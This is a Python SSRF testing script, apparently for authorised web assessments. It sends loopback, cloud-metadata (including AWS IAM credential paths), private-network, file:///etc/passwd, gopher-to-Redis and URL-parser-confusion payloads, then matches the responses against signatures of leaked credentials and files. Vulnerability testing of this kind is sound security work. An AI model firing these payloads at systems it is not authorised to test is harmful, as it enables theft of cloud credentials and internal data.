"""
SSRF Tester (v2)
======================================================
Tests a URL-accepting parameter for Server-Side Request Forgery using
loopback/encoding variants, cloud metadata endpoints across providers,
URL-parser confusion, non-HTTP schemes and optional out-of-band callbacks.

Why this tool exists (security reasoning):
  SSRF lets an attacker make the *server* send requests: to localhost admin
  panels, internal networks, and above all cloud metadata services that hand
  out IAM credentials (the 2019 Capital One breach). It's OWASP Top 10 A10:2021
  and API7:2023. Modern defences (IMDSv2 tokens, metadata headers, egress
  allow-lists) block many naive payloads, so a useful tester must try the
  bypass families and must NOT flag a page just because it contains the word
  "iam" -- v1 did both wrong (and its POST mode never sent the payload at all).

Detection model:
  1. Controls: a non-resolvable host (.invalid) and a blackholed IP (TEST-NET-1)
     establish what "fetch failed" looks like for this endpoint.
  2. Each payload is judged by provider-specific content signatures that are
     absent from the controls (CONFIRMED), or by a clear behavioural
     difference from the failure controls (LIKELY), or timing (INFO).
  3. --callback-url adds blind SSRF: unique tokens you can look for in your
     own OAST/HTTP server logs (e.g. interactsh, Burp Collaborator, a VPS).

Usage:
  python ssrf_tester.py --url "https://app.test/fetch" --param url
  python ssrf_tester.py --url https://app.test/api/preview --method POST --json --param link
  python ssrf_tester.py --url https://app.test/img --param src --allowed-host cdn.app.test
  python ssrf_tester.py --url https://app.test/hook --param target --callback-url https://abc.oast.site
  python ssrf_tester.py --url https://app.test/fetch --param url --groups metadata,schemes -H "Cookie: s=1"

Limitations:
  - Blind SSRF without --callback-url is only inferred from timing/behaviour.
  - IMDSv2 / GCP / Azure require custom request headers the attacker usually
    can't set; a CONFIRMED metadata hit means the app forwards headers or the
    instance still allows IMDSv1 -- both are serious.
  - DNS-rebinding and redirect-chain bypasses need attacker infrastructure
    (use --redirector with your own 30x endpoint).
  - Only test applications you are authorised to assess.
"""

from __future__ import annotations

import argparse
import difflib
import json
import re
import secrets
import ssl
import sys
import time
import urllib.error
import urllib.parse
import urllib.request
from dataclasses import asdict, dataclass
from typing import Dict, List, Optional, Tuple

# (group, payload, description)
PAYLOADS: List[Tuple[str, str, str]] = [
    ("loopback", "http://127.0.0.1/", "IPv4 loopback"),
    ("loopback", "http://localhost/", "localhost name"),
    ("loopback", "http://[::1]/", "IPv6 loopback"),
    ("loopback", "http://0.0.0.0/", "0.0.0.0 (routes to localhost on Linux)"),
    ("loopback", "http://127.1/", "short-form IPv4"),
    ("loopback", "http://2130706433/", "decimal IPv4"),
    ("loopback", "http://0x7f000001/", "hex IPv4"),
    ("loopback", "http://017700000001/", "octal IPv4"),
    ("loopback", "http://[::ffff:127.0.0.1]/", "IPv4-mapped IPv6"),
    ("loopback", "http://127.0.0.1.nip.io/", "wildcard DNS resolving to 127.0.0.1"),
    ("loopback", "http://127.0.0.1:22/", "loopback SSH port (banner leak / port scan)"),
    ("loopback", "http://127.0.0.1:6379/", "loopback Redis"),
    ("metadata", "http://169.254.169.254/latest/meta-data/", "AWS IMDSv1"),
    ("metadata", "http://169.254.169.254/latest/meta-data/iam/security-credentials/", "AWS IAM role creds"),
    ("metadata", "http://[fd00:ec2::254]/latest/meta-data/", "AWS IMDS over IPv6 (Nitro)"),
    ("metadata", "http://169.254.170.2/v2/metadata", "AWS ECS task metadata"),
    ("metadata", "http://metadata.google.internal/computeMetadata/v1/?recursive=true", "GCP metadata"),
    ("metadata", "http://169.254.169.254/metadata/instance?api-version=2021-02-01", "Azure IMDS"),
    ("metadata", "http://169.254.169.254/metadata/v1.json", "DigitalOcean metadata"),
    ("metadata", "http://169.254.169.254/opc/v2/instance/", "Oracle Cloud metadata"),
    ("metadata", "http://100.100.100.200/latest/meta-data/", "Alibaba Cloud metadata"),
    ("metadata", "http://2852039166/latest/meta-data/", "AWS IMDS, decimal-encoded IP"),
    ("metadata", "https://kubernetes.default.svc/api", "Kubernetes API from a pod"),
    ("internal", "http://10.0.0.1/", "RFC1918 10/8"),
    ("internal", "http://172.16.0.1/", "RFC1918 172.16/12"),
    ("internal", "http://192.168.0.1/", "RFC1918 192.168/16"),
    ("schemes", "file:///etc/passwd", "file:// read (Linux)"),
    ("schemes", "file:///c:/windows/win.ini", "file:// read (Windows)"),
    ("schemes", "dict://127.0.0.1:6379/info", "dict:// to Redis"),
    ("schemes", "gopher://127.0.0.1:6379/_INFO%0d%0a", "gopher:// raw TCP to Redis"),
]

CONFUSION = [
    "http://{allowed}@127.0.0.1/", "http://127.0.0.1#@{allowed}/", "http://127.0.0.1%23@{allowed}/",
    "http://{allowed}.127.0.0.1.nip.io/", "http://127.0.0.1/?{allowed}", "http://127.0.0.1\\@{allowed}/",
    "http://{allowed}%2f@127.0.0.1/", "http://169.254.169.254#.{allowed}/latest/meta-data/",
]

SIGNATURES: List[Tuple[str, str, str]] = [
    (r"\bami-id\b[\s\S]{0,400}\binstance-id\b|\binstance-id\b[\s\S]{0,400}\bami-id\b", "AWS EC2 metadata listing", "CRITICAL"),
    (r'"AccessKeyId"\s*:\s*"ASIA', "AWS temporary IAM credentials", "CRITICAL"),
    (r"security-credentials/?\s*$|^[\w+=,.@-]+\s*$", "AWS role listing", "LOW"),   # weak; needs IMDS context
    (r'"TaskARN"\s*:', "AWS ECS task metadata", "CRITICAL"),
    (r'"azEnvironment"|"vmId"\s*:\s*"[0-9a-f-]{36}"', "Azure IMDS document", "CRITICAL"),
    (r'"projectId"\s*:|computeMetadata/v1|"serviceAccounts"\s*:', "GCP metadata document", "CRITICAL"),
    (r'"droplet_id"\s*:', "DigitalOcean metadata", "CRITICAL"),
    (r'"availabilityDomain"\s*:', "Oracle Cloud metadata", "CRITICAL"),
    (r"\bregion-id\b[\s\S]{0,300}\binstance-id\b", "Alibaba Cloud metadata", "CRITICAL"),
    (r'"kind"\s*:\s*"(Status|APIVersions)"', "Kubernetes API response", "HIGH"),
    (r"root:[x*]?:0:0:", "/etc/passwd contents", "CRITICAL"),
    (r"\[fonts\]|; for 16-bit app support", "win.ini contents", "CRITICAL"),
    (r"redis_version:|-NOAUTH|-ERR wrong number of arguments", "Redis response", "HIGH"),
    (r"^SSH-\d\.\d-", "SSH banner", "HIGH"),
]


@dataclass
class Result:
    group: str
    payload: str
    desc: str
    status: int
    length: int
    ms: float
    verdict: str          # CONFIRMED / LIKELY / INFO / -
    severity: str
    evidence: str


class Client:
    def __init__(self, a: argparse.Namespace):
        self.a = a
        self.ctx = ssl.create_default_context()
        if a.insecure:
            self.ctx.check_hostname, self.ctx.verify_mode = False, ssl.CERT_NONE
        self.headers = {"User-Agent": "SSRFTester/2.0 (authorized-testing)"}
        for h in a.header or []:
            k, _, v = h.partition(":")
            self.headers[k.strip()] = v.strip()
        if a.cookie:
            self.headers["Cookie"] = a.cookie
        self.base = dict(urllib.parse.parse_qsl(a.base or "", keep_blank_values=True)) if not a.json else \
            (json.loads(a.base) if a.base else {})
        self.n = 0

    def send(self, value: str) -> Tuple[int, str, float]:
        self.n += 1
        if self.a.delay:
            time.sleep(self.a.delay)
        params = {**self.base, self.a.param: value}
        url, data, hdr = self.a.url, None, dict(self.headers)
        if self.a.method == "GET":
            sep = "&" if urllib.parse.urlsplit(url).query else "?"
            url = url + sep + urllib.parse.urlencode(params)
        elif self.a.json:
            data, hdr["Content-Type"] = json.dumps(params).encode(), "application/json"
        else:
            data, hdr["Content-Type"] = urllib.parse.urlencode(params).encode(), "application/x-www-form-urlencoded"
        req = urllib.request.Request(url, data=data, headers=hdr, method=self.a.method)
        t0 = time.perf_counter()
        try:
            with urllib.request.urlopen(req, timeout=self.a.timeout, context=self.ctx) as r:
                return r.status, r.read(500_000).decode("utf-8", "replace"), (time.perf_counter() - t0) * 1000
        except urllib.error.HTTPError as e:
            return e.code, e.read(500_000).decode("utf-8", "replace"), (time.perf_counter() - t0) * 1000
        except (urllib.error.URLError, OSError):
            return 0, "", (time.perf_counter() - t0) * 1000


def sim(a: str, b: str) -> float:
    return 1.0 if a == b else difflib.SequenceMatcher(None, a[:20000], b[:20000], autojunk=False).quick_ratio()


def judge(group: str, payload: str, status: int, body: str, ms: float,
          controls: List[Tuple[int, str, float]]) -> Tuple[str, str, str]:
    ctrl_bodies = " ".join(c[1] for c in controls)
    for pat, name, sev in SIGNATURES:
        if name in ("AWS role listing",) and "security-credentials" not in payload:
            continue
        m = re.search(pat, body, re.M)
        if m and not re.search(pat, ctrl_bodies, re.M):
            return "CONFIRMED", sev if sev != "LOW" else "HIGH", f"{name}: {m.group(0)[:80]!r}"
    if status == 0:
        return "-", "", ""
    # Behaviour: differs from BOTH failure controls and looks like content was fetched
    if all(sim(body, c[1]) < 0.75 for c in controls) and 200 <= status < 300 and len(body) > 0:
        sev = "HIGH" if group in ("metadata", "schemes") else "MEDIUM"
        return "LIKELY", sev, f"HTTP {status}, {len(body)} bytes; differs from failed-fetch controls"
    slow_ctrl = max(c[2] for c in controls)
    fast_ctrl = min(c[2] for c in controls)
    if group in ("internal", "loopback") and slow_ctrl - fast_ctrl > 2000 and ms < fast_ctrl + 300:
        return "INFO", "LOW", f"{ms:.0f} ms vs blackhole control {slow_ctrl:.0f} ms (host reachable from server?)"
    return "-", "", ""


def main() -> None:
    ap = argparse.ArgumentParser(description="Server-Side Request Forgery tester")
    ap.add_argument("--url", required=True)
    ap.add_argument("--param", required=True)
    ap.add_argument("--method", default="GET", choices=["GET", "POST", "PUT"])
    ap.add_argument("--json", action="store_true", help="Send body as JSON")
    ap.add_argument("--base", help="Other params: 'a=1&b=2' or JSON with --json")
    ap.add_argument("--groups", default="loopback,metadata,internal,schemes,confusion")
    ap.add_argument("--allowed-host", default="example.com",
                    help="Host the app expects; used for parser-confusion payloads")
    ap.add_argument("--callback-url", help="Your OAST/HTTP endpoint for blind SSRF")
    ap.add_argument("--redirector", help="Your URL that 302-redirects to an internal target")
    ap.add_argument("--cookie", default="")
    ap.add_argument("-H", "--header", action="append")
    ap.add_argument("--timeout", type=float, default=10)
    ap.add_argument("--delay", type=float, default=0)
    ap.add_argument("--insecure", action="store_true")
    ap.add_argument("--output-json")
    a = ap.parse_args()
    if a.method == "GET" and a.json:
        ap.error("--json needs POST/PUT")

    c = Client(a)
    groups = set(g.strip() for g in a.groups.split(","))
    print(f"=== SSRF Tester v2 === {a.method} {a.url} param={a.param}")
    controls = [c.send(f"http://ssrf-{secrets.token_hex(4)}.invalid/"), c.send("http://192.0.2.1:81/")]
    for (st, body, ms), name in zip(controls, ("unresolvable host", "blackholed IP")):
        print(f"  control ({name}): HTTP {st}, {len(body)} bytes, {ms:.0f} ms")
    if controls[0][0] == 0 and controls[1][0] == 0:
        print("  [!] Endpoint unreachable; check URL/auth"); sys.exit(2)

    todo = [p for p in PAYLOADS if p[0] in groups]
    if "confusion" in groups:
        todo += [("confusion", t.format(allowed=a.allowed_host), "URL-parser confusion") for t in CONFUSION]
    if a.redirector:
        todo.append(("redirect", a.redirector, "Open-redirect / 30x bounce to internal target"))
    tokens = {}
    if a.callback_url:
        for scheme_note in ("plain", "dns-only"):
            tok = secrets.token_hex(6)
            cb = a.callback_url.rstrip("/") + f"/ssrf-{tok}" if scheme_note == "plain" else \
                re.sub(r"^(https?://)", rf"\g<1>{tok}.", a.callback_url)
            tokens[tok] = cb
            todo.append(("oob", cb, f"Out-of-band callback ({scheme_note})"))

    results: List[Result] = []
    for grp, payload, desc in todo:
        st, body, ms = c.send(payload)
        verdict, sev, ev = judge(grp, payload, st, body, ms, controls)
        results.append(Result(grp, payload, desc, st, len(body), round(ms), verdict, sev, ev))
        mark = {"CONFIRMED": "!!", "LIKELY": "! ", "INFO": "? "}.get(verdict, "  ")
        print(f"  {mark} [{grp:<9}] {payload[:60]:<60} -> {st or 'ERR'} {len(body):>6}B {ms:>6.0f}ms {verdict if verdict != '-' else ''}")

    hits = [r for r in results if r.verdict in ("CONFIRMED", "LIKELY")]
    print(f"\n=== Findings ({len(hits)}) ===")
    for r in sorted(hits, key=lambda x: (x.verdict != "CONFIRMED", x.severity != "CRITICAL")):
        print(f"  [{r.severity}] {r.verdict}: {r.desc} via {r.payload}")
        print(f"      {r.evidence}")
    if tokens:
        print("\n  Blind SSRF: search your callback server logs for these tokens:")
        for t, u in tokens.items():
            print(f"    {t}  ({u})")
    if hits:
        print("\n  Remediation: allow-list destination hosts after resolving DNS (and pin the IP for the "
              "request); block link-local/private/loopback ranges and non-HTTP schemes; disable redirects or "
              "re-validate each hop; enforce IMDSv2 (hop limit 1) on AWS; use egress firewalls/proxies.")
    if a.output_json:
        with open(a.output_json, "w", encoding="utf-8") as f:
            json.dump({"url": a.url, "param": a.param, "requests": c.n, "oob_tokens": tokens,
                       "results": [asdict(r) for r in results]}, f, indent=2)
    sys.exit(1 if any(r.severity in ("CRITICAL", "HIGH") for r in hits) else 0)


if __name__ == "__main__":
    main()
